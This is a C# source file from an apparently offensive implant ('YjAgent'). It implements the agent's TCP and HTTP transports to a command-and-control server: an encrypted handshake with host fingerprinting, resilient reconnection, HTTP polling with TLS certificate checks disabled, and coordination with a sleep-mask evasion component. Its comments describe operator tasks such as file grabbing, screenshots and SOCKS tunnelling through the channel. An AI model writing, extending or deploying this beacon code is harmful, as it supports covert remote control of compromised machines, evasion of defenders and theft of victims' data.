// 自动拆分自 YjAgent.cs（1.0.7）：传输基类 + TCP/HTTP
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public abstract class Transport
    {
        public string Name = "base";
        public SecureChannel Channel;
        public byte[] BuildId;
        public byte[] Psk;
        public string SessionId = "";
        // F2：由 Agent 按当前端点注入；参数less 构造保持旧行为（读 Cfg）。
        public string Host = Cfg.Host;
        public int Port = Cfg.Port;
        public string Kind = Cfg.Transport_;
        public string UriPollPath = Cfg.UriPoll;
        public string AgentString = Cfg.UserAgent;
        public string EndpointMode = Cfg.Mode;
        public bool LastOk = true;

        public abstract void Connect();
        public abstract List<Dictionary<string, object>> Roundtrip(byte[] payload);
        public virtual void Close() { }

        protected void ApplyEndpoint(Endpoint ep)
        {
            if (ep == null) return;
            Host = ep.Host;
            Port = ep.Port;
            Kind = ep.Transport;
            UriPollPath = ep.UriPoll;
            AgentString = ep.UserAgent;
            EndpointMode = ep.Mode;
            Name = ep.Transport;
        }

        protected void Init()
        {
            BuildId = Convert.FromBase64String(Cfg.BuildIdB64);
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Psk = Proto.DerivePsk(serverPub, Convert.FromBase64String(Cfg.BuildTokenB64));
        }

        protected SecureChannel DoHandshakeClient(byte[] serverPub, Func<byte[], byte[]> exchange)
        {
            // 带上主机指纹走 v3。服务端拿它区分同一个 NAT 后面的两台机器——
            // 握手阶段还没有任何别的信息可用（IP 撞、build_id 共用、
            // hostname 要等 REGISTER 才报）。
            byte[] p256 = null;
            if (!string.IsNullOrEmpty(Cfg.ServerP256PubB64))
                p256 = Convert.FromBase64String(Cfg.ServerP256PubB64);
            if (p256 != null)
            {
                object[] hs4 = Proto.ClientHelloV4(p256, BuildId, Util.HostUid());
                byte[] ack4;
                try { ack4 = exchange((byte[])hs4[0]); }
                catch { ((V4Crypto.P256KeyPair)hs4[1]).Dispose(); throw; }
                if (ack4 == null)
                {
                    ((V4Crypto.P256KeyPair)hs4[1]).Dispose();
                    throw new ProtocolException("握手无应答");
                }
                return Proto.ClientFinishV4(p256, (V4Crypto.P256KeyPair)hs4[1],
                                            (byte[])hs4[2], (byte[])hs4[3], ack4, Psk);
            }
            object[] hs = Proto.ClientHello(serverPub, BuildId, Util.HostUid());
            byte[] hello = (byte[])hs[0];
            byte[] ack = exchange(hello);
            if (ack == null) throw new ProtocolException("握手无应答");
            return Proto.ClientFinish(serverPub, (byte[])hs[1], (byte[])hs[2],
                                      (byte[])hs[3], ack, Psk, hello[2]);
        }

        protected static List<Dictionary<string, object>> DecodeFrames(byte[] blob, SecureChannel ch)
        {
            var outp = new List<Dictionary<string, object>>();
            if (blob == null || blob.Length == 0) return outp;
            var fr = new FrameReader();
            foreach (byte[] sealed_ in fr.Feed(blob))
            {
                byte[] pt = ch.Open(sealed_);
                if (pt == null) continue;
                try { outp.Add(Proto.ParseEnvelope(pt)); }
                catch (ProtocolException) { }
            }
            return outp;
        }
    }

    // ============================================================ TCP 传输 ==
    public class TcpTransport : Transport
    {
        public TcpClient Client;
        public NetworkStream Stream;
        readonly object _sendLock = new object();
        int _readTimeoutSeconds = 0;

        public TcpTransport() { Name = "tcp"; Init(); }
        public TcpTransport(Endpoint ep) : this() { ApplyEndpoint(ep); }

        public void SetReadTimeoutSeconds(int seconds)
        {
            if (seconds < 60) seconds = 60;
            if (seconds > 259200) seconds = 259200;
            _readTimeoutSeconds = seconds;
            try
            {
                if (Stream != null) Stream.ReadTimeout = seconds * 1000;
            }
            catch (Exception) { }
        }

        public override void Connect()
        {
            Client = new TcpClient();
            Client.Connect(Host, Port);
            Stream = Client.GetStream();
            // 内核 keepalive：空闲 30 秒开始探测、每 5 秒一次、3 次无响应报错。
            //
            // Windows 默认空闲 2 小时才探测，对 C2 等于「链路早死了但 socket
            // 还挂在 ESTABLISHED」：Stream.Read 一直阻塞，读线程不退出，
            // SessionAlive 恒 true，PING 写进内核缓冲就算成功，本地看着正常、
            // 服务端早已判死。换网、NAT 表项老化、合盖唤醒全落进这个坑。
            // 用 SIO_KEEPALIVE_VALS(0x98000004) 改成上面的值，45 秒内
            // Read/Write 抛异常，读线程退出 → SessionAlive=false → 重连。
            try
            {
                Client.Client.SetSocketOption(SocketOptionLevel.Socket,
                                              SocketOptionName.KeepAlive, true);
                byte[] ka = new byte[12];
                BitConverter.GetBytes(1).CopyTo(ka, 0);        // onoff
                BitConverter.GetBytes(30000).CopyTo(ka, 4);    // 空闲 30s 起探
                BitConverter.GetBytes(5000).CopyTo(ka, 8);     // 每 5s 一次
                Client.Client.IOControl(unchecked((int)0x98000004), ka, null);
            }
            catch (Exception) { }
            // 读超时不能是 Infinite。
            //
            // keepalive 只在内核收到 RST 或探测无响应时才让 Read 抛异常。
            // 休眠（S3/S0ix）期间网卡下电、时钟冻结，唤醒后 NAT 表项已回收、
            // 对端不可达，家用路由器直接静默丢弃，内核既无 RST 也发不出探测包，
            // Read 永久阻塞。此时 SessionAlive 恒 true，TickCount 冻结导致
            // idle 永远是小的，表现是「睡醒之后永不上线」。
            // 有限超时到点抛 IOException，读线程退出、主循环重连。
            // 取值按心跳周期放大，正常空闲连接不会被误杀。
            int readTo = _readTimeoutSeconds > 0
                ? _readTimeoutSeconds
                : Math.Max(180, Math.Min(900, Cfg.Sleep * 3 + 60));
            Stream.ReadTimeout = readTo * 1000;
            Stream.WriteTimeout = 30000;
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Channel = DoHandshakeClient(serverPub, delegate (byte[] hello)
            {
                Stream.Write(hello, 0, hello.Length);
                Stream.Flush();
                return ReadExact(Proto.AckLenFor(hello[2]));
            });
        }

        byte[] ReadExact(int n)
        {
            byte[] buf = new byte[n];
            int got = 0;
            while (got < n)
            {
                int r = Stream.Read(buf, got, n - got);
                if (r <= 0) throw new ProtocolException("连接提前关闭");
                got += r;
            }
            return buf;
        }

        /// <summary>加密并写入一条信封。多线程安全。</summary>
        public void SendFrame(byte[] payload)
        {
            // 两个临界区必须分离，不能嵌套。
            //
            // EvasionDeep.Xz 在 sleep-mask 期间被持锁整个休眠期（分钟级）。
            // 网络写若也放在它里面：对端不读 → 发送缓冲满 → 本线程持 Xz 卡在
            // Stream.Write → 读线程要拿 Xz 才能 Open → 双向互等，会话僵死到
            // 写超时（30s）才恢复，表现是「每隔一阵子卡半分钟」。
            // 顺序：先在 Xz 内完成加密（密钥可能是明文也可能是密文，必须与
            // 掩码互斥），拿到密文立刻释放 Xz，再在 _sendLock 内做可能阻塞的
            // 网络写。Channel.Seal 内部自带串行锁，负责 TxSeq 不重复。
            byte[] blob;
            lock (EvasionDeep.Xz)
            {
                blob = Channel.Seal(payload);
            }
            lock (_sendLock)
            {
                Stream.Write(blob, 0, blob.Length);
                Stream.Flush();
            }
        }

        public override List<Dictionary<string, object>> Roundtrip(byte[] payload)
        {
            SendFrame(payload);
            return new List<Dictionary<string, object>>();
        }

        /// <summary>阻塞读循环，每条信封回调一次。返回即表示连接断开。</summary>
        public void ReadLoop(Action<Dictionary<string, object>> onEnv)
        {
            var fr = new FrameReader();
            byte[] buf = new byte[65536];
            while (true)
            {
                int n;
                try { n = Stream.Read(buf, 0, buf.Length); }
                catch (Exception ex)
                {
                    // 读异常必须留痕：读超时 / 对端 RST / 本地 socket 被别的线程
                    // Close 掉，这三种情况在日志里必须能区分开，否则「掉线」
                    // 永远只能靠猜。
                    Agent.Log("read: " + ex.GetType().Name + ": " + ex.Message);
                    return;
                }
                if (n <= 0) { Agent.Log("read: 对端关闭连接 (n=0)"); return; }
                byte[] chunk = new byte[n];
                Buffer.BlockCopy(buf, 0, chunk, 0, n);
                List<byte[]> frames;
                try { frames = fr.Feed(chunk); }
                catch (ProtocolException ex) { Agent.Log("frame: " + ex.Message); return; }
                foreach (byte[] sealed_ in frames)
                {
                    byte[] pt;
                    // 与 sleep mask 互斥：掩码期间密钥不可用。
                    //
                    // Open 必须单独 try。裸露在 foreach 里时，任何一次解密异常
                    // （密钥被掩码写坏、Nonce 参数异常）都会掀掉整个读循环，
                    // 线程静默死亡、会话不恢复。单帧解不开只丢这一帧。
                    try
                    {
                        lock (EvasionDeep.Xz) { pt = Channel.Open(sealed_); }
                    }
                    catch (Exception ex)
                    {
                        Agent.Log("open: " + ex.GetType().Name + ": " + ex.Message);
                        continue;
                    }
                    if (pt == null) continue;
                    Dictionary<string, object> env;
                    try { env = Proto.ParseEnvelope(pt); }
                    catch (ProtocolException) { continue; }
                    try { onEnv(env); }
                    catch (Exception ex)
                    {
                        Agent.Log("env: " + ex.GetType().Name + ": " + ex.Message);
                    }
                }
            }
        }

        public override void Close()
        {
            try { if (Stream != null) Stream.Close(); } catch (Exception) { }
            try { if (Client != null) Client.Close(); } catch (Exception) { }
        }
    }

    // =========================================================== HTTP 传输 ==
    public class HttpTransport : Transport
    {
        string _scheme;
        string _base;

        public HttpTransport() { Name = "http"; Init(); }
        public HttpTransport(Endpoint ep) : this() { ApplyEndpoint(ep); }

        public override void Connect()
        {
            _scheme = Kind == "https" ? "https" : "http";
            _base = _scheme + "://" + Host + ":" + Port;
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Channel = DoHandshakeClient(serverPub, delegate (byte[] hello)
            {
                byte[] ack;
                int st = Post("/__yj_hs", hello, null, out ack);
                if (st != 200) throw new ProtocolException("握手 HTTP " + st);
                return ack;
            });
            // v3 握手带 host_uid，HTTP 轮询头的 sid 必须同源（sid3），
            // 否则同一 NAT 后多台主机会被服务端当成同一个会话互相顶掉。
            SessionId = Proto.SessionIdForHost(BuildId, Util.HostUid());
        }

        int Post(string path, byte[] body, string sessionHeader, out byte[] resp)
        {
            resp = null;
            try
            {
                ServicePointManager.ServerCertificateValidationCallback =
                    delegate { return true; };
                ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

                var req = (HttpWebRequest)WebRequest.Create(_base + path);
                req.Method = "POST";
                req.ContentType = "application/octet-stream";
                req.UserAgent = AgentString;
                // 超时按载荷大小分档。小包短超时，避免心跳被拖住。
                //
                // HTTP 轨的 download / grab / screenshot 都走这条通道：
                // 32MB 在 1Mbps 上行要 4 分钟以上，固定 20s 必超时；而 Post
                // 超时只返回状态码 0、resp 为 null，Roundtrip 静默返回空表，
                // 操作员看到「任务成功但文件 0 字节」，无任何报错。
                int timeout = 20000;
                int bodyLen = (body == null) ? 0 : body.Length;
                if (bodyLen > 8 * 1024 * 1024) timeout = 600000;
                else if (bodyLen > 1024 * 1024) timeout = 240000;
                else if (bodyLen > 128 * 1024) timeout = 60000;
                req.Timeout = timeout;
                req.ReadWriteTimeout = timeout;
                req.KeepAlive = false;
                if (sessionHeader != null) req.Headers["X-Yj-Session"] = sessionHeader;
                if (body != null)
                {
                    req.ContentLength = body.Length;
                    using (var s = req.GetRequestStream()) s.Write(body, 0, body.Length);
                }
                else
                {
                    req.ContentLength = 0;
                }
                using (var r = (HttpWebResponse)req.GetResponse())
                {
                    using (var ms = new MemoryStream())
                    {
                        using (var rs = r.GetResponseStream()) rs.CopyTo(ms);
                        resp = ms.ToArray();
                    }
                    return (int)r.StatusCode;
                }
            }
            catch (WebException wex)
            {
                var hr = wex.Response as HttpWebResponse;
                return hr == null ? 0 : (int)hr.StatusCode;
            }
            catch (Exception)
            {
                return 0;
            }
        }

        public override List<Dictionary<string, object>> Roundtrip(byte[] payload)
        {
            // 与 sleep mask 互斥，且与 TCP 侧保持一致。
            //
            // SOCKS 流转发会为每条连接新建线程、经 SendStream 并发调
            // Roundtrip。掩码期间密钥是密文，Seal 出来的是乱码帧，对端一律
            // 解不开，表现为「睡眠之后流突然不通」。Channel 内部已保证序号
            // 串行，这里只需不与掩码窗口重叠。
            //
            // 但不能死等：mask 期间 Xl 持锁整个休眠期（默认 60 秒，可任意大）。
            // beacon 靠轮询存活，服务端会按超时回收会话，阻塞整段休眠会拿到
            // 非 200、返回空表，操作员看到「执行 mask 后会话掉线」。
            // 用 TryEnter 带超时：拿不到就本轮不发、返回空表，进下一轮。
            byte[] blob = null;
            LastOk = true;
            if (!Monitor.TryEnter(EvasionDeep.Xz, 5000))
            {
                LastOk = false;
                return new List<Dictionary<string, object>>();
            }
            try { blob = Channel.Seal(payload); }
            finally { Monitor.Exit(EvasionDeep.Xz); }

            byte[] data;
            int st = Post(UriPollPath, blob, SessionId, out data);
            if (st != 200)
            {
                // F2：不能把非 200 静默当成「本轮没有任务的空列表」，
                // 否则主端点被墙后 beacon 永远以为自己还活着。
                LastOk = false;
                throw new ProtocolException("poll HTTP " + st);
            }
            List<Dictionary<string, object>> outp;
            if (!Monitor.TryEnter(EvasionDeep.Xz, 5000))
                return new List<Dictionary<string, object>>();
            try { outp = DecodeFrames(data, Channel); }
            finally { Monitor.Exit(EvasionDeep.Xz); }
            return outp;
        }
    }
}
